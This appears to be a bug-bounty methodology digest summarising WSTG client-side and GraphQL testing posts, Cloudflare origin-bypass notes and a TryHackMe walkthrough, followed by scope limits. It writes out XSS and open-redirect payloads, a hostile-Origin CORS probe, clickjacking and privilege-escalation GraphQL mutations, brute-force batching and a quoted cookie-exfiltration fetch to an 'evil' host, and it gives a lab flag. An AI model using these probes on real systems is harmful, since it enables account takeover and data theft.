- Probes: `https://example.com/page#<img src=x onerror=...>` · `https://example.com/#javascript:...` — fragment payloads never hit the server/logs. Floor: benign DOM marker/console.log, not the post's cookie-exfil example. Trace via DevTools, Burp DOM Invader; grep JS for sinks and walk back to sources.
**CLNT-03 HTML injection** — inject `<h1>test</h1>`, `<iframe>`, fake login `<form>` into reflected/stored inputs; rendered = content injection (phishing/hidden forms).
**CLNT-04 open redirect** — `?url=https://evil.example`, `?next=//evil.example`, client-side `#?returnTo=https://evil.example`; bypasses `//evil`, `https:evil`, `https://example.com.evil`, `https://example.com@evil`, encodings. Escalation: OAuth token theft via redirect_uri chains.
**CLNT-05 CSS injection** — `}body{background:red}` probe, `@import`, attribute-selector probes in `<style>` or `style=` contexts; ceiling = attribute-selector leak of a secret via background-image requests (own account).
**CLNT-06 resource manipulation** — params/hash values setting resource URLs (`?template=`, `?widget=`): point at attacker-controlled host or `javascript:`; script-src control = XSS, fetch URL control = CSPT-like.
**CLNT-07 CORS** — `curl -si https://api.example.com/me -H 'Origin: https://evil.example' | grep -i access-control`; bad: ACAO reflects any origin + `ACAC: true`; `*` with credentials (browser blocks, but config smell); `ACAO: null` (sandboxed iframe gives null origin); weak checks `evil-example.com`, `example.com.evil.com`, substring. PoC (own victim session): `fetch(url,{credentials:'include'})` from attacker origin and display/log the response in the attacker page (Floor: do not exfil to third-party endpoints; show readability).
**CLNT-08 cross-site flashing** — legacy: decompile SWF, review FlashVars → `getURL`/`ExternalInterface`, `allowScriptAccess`.
**CLNT-09 clickjacking** — `<iframe src="https://example.com/account/settings" style="opacity:0.1"></iframe>`; check `X-Frame-Options: DENY/SAMEORIGIN` and CSP `frame-ancestors`; must show a state-changing click still works inside the frame (SameSite / framebusters may neutralise).
**CLNT-10 WebSockets** — Burp WS interception; `wss://` vs `ws://`; handshake Origin validation (CSWSH: connect from another origin with victim cookies); authz per message not just handshake; XSS/SQLi via message bodies.
**CLNT-11 postMessage** — find `addEventListener('message', ...)`; vulnerable shape: no `event.origin` check + `innerHTML = e.data`; sender side `postMessage(data, '*')` leaks to any parent/opener.
**CLNT-12 browser storage** — DevTools → Application: session tokens/JWTs/PII/secrets in localStorage/sessionStorage/IndexedDB/WebSQL; localStorage readable by any same-origin script (XSS steals it, unlike HttpOnly cookie); check cleared on logout.
**CLNT-13 XSSI** — JS/JSONP endpoints carrying user data; include via `<script src>` cross-origin, read via JSONP callback or overridden constructors; defences: anti-XSSI prefix `)]}',\n`, correct JSON Content-Type, auth + CORS instead of JSONP.
**Fix markers** — `textContent`, `DOMPurify.sanitize`, CSP `default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'`; CORS exact-match Set + `Vary: Origin`.
### Maps to
- `methodology/cards/vuln/dom-xss.md`, `methodology/cards/vuln/xss-cross-site-scripting.md`, `methodology/cards/vuln/content-spoofing-text-injection.md`, `methodology/cards/vuln/dangling-markup-html-scriptless-injection.md`, `methodology/cards/vuln/open-redirect.md`, `methodology/cards/vuln/css-injection.md`, `methodology/cards/vuln/client-side-path-traversal.md`, `methodology/cards/vuln/cors-bypass.md`, `methodology/cards/vuln/clickjacking.md`, `methodology/cards/vuln/websocket-attacks.md`, `methodology/cards/vuln/postmessage-vulnerabilities.md`, `methodology/cards/vuln/xssi-cross-site-script-inclusion.md`, `methodology/cards/vuln/content-security-policy-csp-bypass.md`, `methodology/cards/vuln/oauth-to-account-takeover.md`, `methodology/cards/tool/dom-invader.md`; skills `xss`, `open-redirect`, `cors`, `clickjacking`, `websocket`, `postmessage`, `xssi`, `csp-bypass`.

## OWASP WSTG: Part 13 - API Testing (GraphQL)
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-13-api-testing/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-13-api-testing.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — introspection = full schema; authz (BOLA/BFLA) #1 API risk; nesting/batching change DoS and brute force; earlier tests still apply; schema discipline fixes.
- GraphQL's extra attack surface — single endpoint → introspection, per-resolver authz, argument injection, nested/aliased DoS, batching.
- WSTG-APIT-01 §1 Introspection — schema query, GraphiQL/Playground/Voyager/InQL, field suggestions leak.
- §2 Authorization — BOLA `user(id:)`, BFLA admin mutations with low-priv token.
- §3 Injection — SQLi/NoSQLi via arguments, XSS in returned data, sqlmap on captured request.
- §4 DoS via queries — deep circular nesting, alias multiplication.
- §5 Batching attacks — aliases/batched ops defeat per-request rate limits.
- Beyond GraphQL — OWASP API Top 10 (2023) mapped onto series parts; practical REST steps (spec/reconstruct, import to Burp/Postman, two accounts, shadow endpoints).
- Worked example — introspection reveals `promoteToAdmin` → BFLA → alias-batched login brute; Apollo fix (introspection off, depthLimit/complexity, noBatchedMutations, resolver authz).
- Series end-to-end summary, hands-on practice, checklist, references.
### Techniques, checks & commands
**Introspection**
- `query IntrospectionQuery { __schema { types { name fields { name } } queryType { name } mutationType { name } } }`; quick mutation list: `curl -s URL/graphql -H 'Content-Type: application/json' -d '{"query":"{ __schema { mutationType { fields { name } } } }"}' | jq` → look for hidden admin/debug mutations (e.g. `promoteToAdmin`). Explore with GraphiQL, Playground, Voyager, InQL. Introspection off → field suggestions ("Did you mean") still leak names. Exposed GraphiQL/Playground UI in prod is itself a note.
**Authz**
- BOLA: `user(id: <B>)` with A's token. BFLA: `mutation { deleteUser(id: "2") { success } }` / `mutation { promoteToAdmin(userId: "me") { id role } }` as normal user → `"role":"ADMIN"` = finding (floor: target own account/test objects only).
**Injection** — Part 8 probes inside arguments; XSS in fields rendered by the client; `sqlmap -r graphql_request.txt` with marked injection point.
**DoS** — deep nesting `{ a { b { a { b { ... } } } } }` and heavy aliasing: only a small low-multiplier probe to show missing depth/complexity limits (Floor: no availability impact).
**Batching** — aliases `{ a: login(user:"x", pass:"1"){ok} b: login(...){ok} ... }` or array-batched operations in one HTTP request; check whether limiter counts operations or requests. Floor: own account, small count.
**Generic API (Top 10 2023)** — API1 BOLA, API2 broken auth, API3 object property level authz (mass assignment / excessive data exposure), API4 unrestricted resource consumption, API5 BFLA, API6 unrestricted access to business flows, API7 SSRF, API8 misconfig, API9 improper inventory (shadow/old versions), API10 unsafe consumption of third-party APIs.
- Steps: obtain OpenAPI/Swagger or reconstruct from the web client's Chrome HAR (no intercepting proxy — Floor §1.7) and the mobile client via the TLS-interception playbook (operator's own device); import into Burp/Postman; drive every endpoint with two accounts; hunt shadow endpoints (old versions, undocumented routes) that skipped current controls.
**Fix markers** — Apollo `introspection: NODE_ENV !== 'production'`, `validationRules: [depthLimit(7), createComplexityLimitRule(1000)]`, `noBatchedMutations()`, resolver `if (!ctx.user?.isAdmin) throw ForbiddenError`; `graphql-constraint-directive` for input validation.
### Maps to
- `methodology/cards/vuln/graphql.md`, `methodology/cards/vuln/web-api-pentesting.md`, `methodology/cards/vuln/idor.md`, `methodology/cards/vuln/mass-assignment-cwe-915.md`, `methodology/cards/vuln/rate-limit-bypass.md`, `methodology/cards/vuln/application-layer-dos.md`, `methodology/cards/tech/swagger-openapi-ui.md`, `methodology/cards/tool/sqlmap.md`; skills `graphql`, `api-misconfig`, `idor`, `rate-limit-bypass`.

## The Deep Infrastructure Architecture of Cloudflare
source: https://3bdo-fathi.github.io/posts/understanding-how-cloudflare-really-works/  ·  file: knowledge/3bdo-fathi/standalone/understanding-how-cloudflare-really-works.md
relevance: web-bb-support
### Topics (complete)
- Intro — Cloudflare as a distributed system, not just CDN/WAF; request lifecycle focus.
- 1. Traffic ingestion: BGP Anycast & asymmetric routing — every PoP announces the same prefixes (e.g. 104.16.0.1); nearest-by-BGP routing; mid-session route changes rare.
- Inside the DC: Unimog L4 load balancing — XDP-based, ECMP spread + consistent-hash "daisy chain" with second-chance lookup to keep live connections; no inter-DC forwarding.
- 2. Kernel-level packet processing: XDP/eBPF — L4Drop drops L3/L4 floods before `sk_buff` allocation using signatures from the `dosd` daemon; sequence: anycast PoP → XDP drop → TLS termination + WAF → cache lookup → origin (Authenticated Origin Pull).
- 3. Application layer: NGINX → Rust — Pingora (2022, OSS 2024) for origin-facing connections with shared pool; FL2 (2025) edge proxy on Oxy framework.
- Inside the edge pipeline — WAF inline in edge proxy, Ruleset Engine with Wireshark-like expressions matched by Rust `wirefilter`; Quicksilver global KV for config replicated in seconds.
- 4. Keyless SSL — edge does handshake, customer keyserver performs the private-key signature.
- TLS 1.3 & 0-RTT — per-zone, early data only accepted for safe GETs (initially no query strings), marked with `Cf-0rtt-Unique`, origin can answer `425 Too Early` (RFC 8470).
- 5. Security implications: bypassing matrix — through-CF vs direct-to-origin path.
- Direct-to-origin vulnerability — origin IP known = WAF/DDoS layers skipped.
- Hardening — Cloudflare Tunnel (`cloudflared`, no inbound ports), Authenticated Origin Pulls (zone/per-hostname cert, not global), IP ACL to CF ranges (proves CF, not your zone), origin-IP leak hunting.
- Conclusion, references.
### Techniques, checks & commands
- Fingerprint: CF anycast ranges (cloudflare.com/ips), `cf-ray`, CF 403/Managed Challenge pages = WAF in path; edge cache hit/miss decides origin contact.
- Direct-to-origin hypothesis (operator-gated, origin must itself be in scope): find origin IP via historical DNS, MX/SPF records, TLS certs indexed in Censys/Shodan, and outbound requests the origin makes (webhooks, image/URL fetchers → own OAST listener sees the origin's egress IP). Then request the origin IP with the target `Host` header and compare to the CF-fronted response.
- Origin-lock assessment: (a) Tunnel/originless → origin-IP hunting is a dead end; (b) AOP with Cloudflare's global cert or (c) IP ACL limited to CF ranges only prove "came via Cloudflare", not "via the victim's zone" → bypass by routing through an attacker-controlled CF zone pointed at the origin (WAF rules of victim zone not applied).
- 0-RTT replay angle: if a zone has 0-RTT on and an app has a state-changing GET, early data is replayable; `Cf-0rtt-Unique` header at the origin marks early-data requests; a correct origin returns `425 Too Early` for unsafe ones. Note as hypothesis only (needs network-position replay; rarely demonstrable in BB).
- WAF mechanics note: managed rules match headers/URI/body pre-cache, so WAF bypass reasoning should consider normalization done by FL2 before wirefilter matching (literal-match vs decoded-match experiments).
### Maps to
- `methodology/cards/tech/uncovering-cloudflare.md`, `methodology/cards/vuln/proxy-waf-protections-bypass.md`, `methodology/cards/vuln/cache-deception.md`, `methodology/cards/vuln/ssrf-server-side-request-forgery.md`; skills `waf-bypass`, `cache-poison`, `osint-methodology`; arsenal T-0009 (CF edge suffix block decode-mismatch) is a related CF-edge primitive.

## TryHackMe Walkthrough: Intro to Pipeline Automation (DevSecOps)
source: https://3bdo-fathi.github.io/posts/tryhackme-intro-to-pipeline-automation-walkthrough/  ·  file: knowledge/3bdo-fathi/standalone/tryhackme-intro-to-pipeline-automation-walkthrough.md
relevance: appsec-code-review
### Topics (complete)
- Room map / framing — automation speeds delivery but moves the target from people's creds to the pipeline itself.
- Introduction — owning a pipeline stage = tampering with everything that flows through it.
- DevOps pipelines explained — plan → source/VC → dependencies → automated testing → CI/CD → environments (deploy target = Environment).
- Source code & version control — repo access control, change tracking, Git (distributed) vs SVN (centralized); secrets persist in history; GittyLeaks case study (Gitleaks is the maintained equivalent).
- Dependency management — external (PyPI, NuGet, RubyGems; jQuery) vs internal (Artifactory, Azure Artifacts) dependencies; Log4Shell case study.
- Automated testing — unit/integration ≠ security; SAST (source) vs DAST (running app, injects cases); manual pentest still needed for logic/access control; poorly planned scanner rollout disrupts delivery.
- CI/CD — trigger → build → test → deploy → deliver; build orchestrator vs build agents; shared DEV/PROD agents let a compromised DEV build persist and poison PROD (PPE, insufficient pipeline access control).
- Environments — DEV (weakest), UAT, PreProd, PROD, DR/HA; blue/green & canary; IaC & containers; host hardening; developer bypasses (MFA/OTP/CAPTCHA shortcuts) leaking into PROD.
- Challenge — order stages and match risks (secret leakage, supply chain, poisoned builds, missed logic flaws, environment bypasses); room flag.
- All answers table, where to go deeper, references.
### Techniques, checks & commands
- History secret scan: `export PATH=/home/kali/.local/bin:$PATH; gittyleaks --link https://github.com/<org>/<repo>` (or `gitleaks`, `trufflehog git ... --only-verified`) on in-scope public repos of the target; report secrets, never use them.
- Dependency angle: internal package names (from Artifactory/Azure Artifacts refs in bundles, lockfiles, source maps) not claimed on public registries = dependency-confusion lead (desk check only; claiming a name is operator decision).
- Environment ladder for recon: DEV/UAT/staging/preprod hosts are typically weaker (debug on, test accounts, relaxed auth) — enumerate them (dev., uat., staging., preprod., canary/blue-green hostnames) and test parity with PROD.
- Developer bypasses in PROD: look for test-mode toggles carried into production — magic OTP/2FA codes, CAPTCHA skip params/headers, `debug`/`test` flags, hard-coded bypass users in JS/config; verify on own account only.
- CI/CD (gray box / if pipeline in scope): shared build agents across DEV and PROD, non-ephemeral agents, who can edit pipeline definitions (poisoned pipeline execution) — map to OWASP Top 10 CI/CD Security Risks.
- Room answers (reference): Environment · Github · Gitlab · GittyLeaks · Internal · External · Pypi · Log4j · SAST · DAST · Nay · Continuous Integration · Continuous Delivery · build orchestrator · build agent · DEV · UAT · PreProd · Developer Bypasses · flag `THM{Pipeline.Automation.Is.Fun}`.
### Maps to
- `methodology/cards/recon/github-leaked-secrets.md`, `methodology/cards/tech/git.md`, `methodology/cards/vuln/dependency-confusion.md`, `methodology/cards/vuln/jndi-java-naming-and-directory-interface-and-log4shell.md`, `methodology/cards/tech/artifactory-hacking-guide.md`, `methodology/cards/vuln/2fa-bypass.md`, `methodology/cards/vuln/captcha-bypass.md`, `methodology/cards/tool/code-review-tools.md`; skills `supply-chain-attack-recon`, `dependency-confusion`, `mfa-bypass`, `captcha-bypass`.

## Bucket summary (wstg)
- posts covered: 15/15 (WSTG parts 1-13 + Cloudflare internals + THM Intro to Pipeline Automation), all read in full. Companion coverage checklist: /tmp/claude-1000/s/721524242103/scratchpad/distill/wstg-checklist.md (WSTG v4.2 IDs, 110 WSTG rows incl. INPV-05.x/11.1 sub-tests and APIT-01 sub-areas, plus 10 API Top 10 2023 companion rows).
- new-card candidates:
  - Cloud storage bucket misconfiguration (WSTG-CONF-11) — S3/Azure Blob/GCS discovery from HTML/JS/DNS, anonymous list/read/write, "any authenticated AWS user" ACL; no card covers bucket ACL testing (only file-upload direct-to-bucket policy and recon bucket brute-force).
  - Verbose error handling & fail-open (WSTG-ERRH-01/02) — systematic error-provocation matrix + fail-open check; currently scattered across tech/pentesting-web.md and framework cards.
  - Weak TLS / cleartext transport (WSTG-CRYP-01/03) — testssl/sslscan findings, mixed content, creds over HTTP; no card (mostly OOS in BB, but a coverage row).
  - Function-level authorization / role-matrix testing (WSTG-ATHZ-02/03, IDNT-01/03) — capture-as-admin/replay-as-low-priv, provisioning escalation; BFLA lives only inside web-api-pentesting.md and idor.md.
  - Browser storage review (WSTG-CLNT-12) — tokens/PII in localStorage/IndexedDB, logout clearing; no dedicated card.
  - Format-string / native-component input (WSTG-INPV-13) — no web card (memory-corruption skill exists); low priority.
  - Cross-site flashing / RIA policy (WSTG-CLNT-08, CONF-08) — legacy; reference-only, probably not worth a card.
  - Server file-permission review (WSTG-CONF-09) and HTTP incoming-request monitoring (WSTG-INPV-16) — gray-box/ops only; checklist rows, not cards.
- arsenal candidates: none (all material is textbook WSTG; named real-world cases — Uber source-map leaks, Capital One 2019 SSRF→IMDS→S3, LinkedIn 2012 unsalted hashes — are well-known public incidents, not novel primitives).
- floor flags:
  - Part 2/3: Google-dork and git-dumper/trufflehog harvesting is fine, but secrets found must be reported, never used (Floor §1.3).
  - Part 3 CONF-06/CONF-11: PUT upload and `aws s3 cp ... --no-sign-request` write tests — only harmless marker files with explicit permission; never overwrite existing objects.
  - Part 5 ATHN-02/03: hydra default-credential spraying and lockout testing can lock out real users (lockout-DoS) — controlled accounts only, operator-fired, small vendor lists.
  - Part 6 ATHZ-04 / worked example: ffuf `seq 10000 10999` IDOR sweep and Part 8 `sqlmap --dump -T users` are mass-extraction — reference only; one redacted record is the proof.
  - Part 6/8: LFI log poisoning → RCE and Part 11 zip-slip to `/etc/cron.d/` — destructive/persistence steps, reference only.
  - Part 8 INPV-13 buffer overflow fuzzing and Part 13 / Part 11 deep-nesting GraphQL queries, zip bombs — availability impact (DoS), reference only beyond a single small probe.
  - Part 8 INPV-19 / Capital One example: pulling IAM credentials from 169.254.169.254 — the proof stops at ONE credential document (unless the program's rules forbid it), redacted at capture, never used; the S3 pull with those creds stays reference only.
  - Part 8/12 payload examples use `alert(document.domain)` and cookie-exfil `fetch('https://evil/?c='+document.cookie)` / `sendBeacon` — replace with benign DOM marker / console.log in any staging.
  - Part 10: `hashcat` cracking of leaked hashes — never on third-party user data.
  - Cloudflare post: direct-to-origin and "through your own CF zone" bypass — origin must be in scope; L3/L4 DDoS material is reference only.
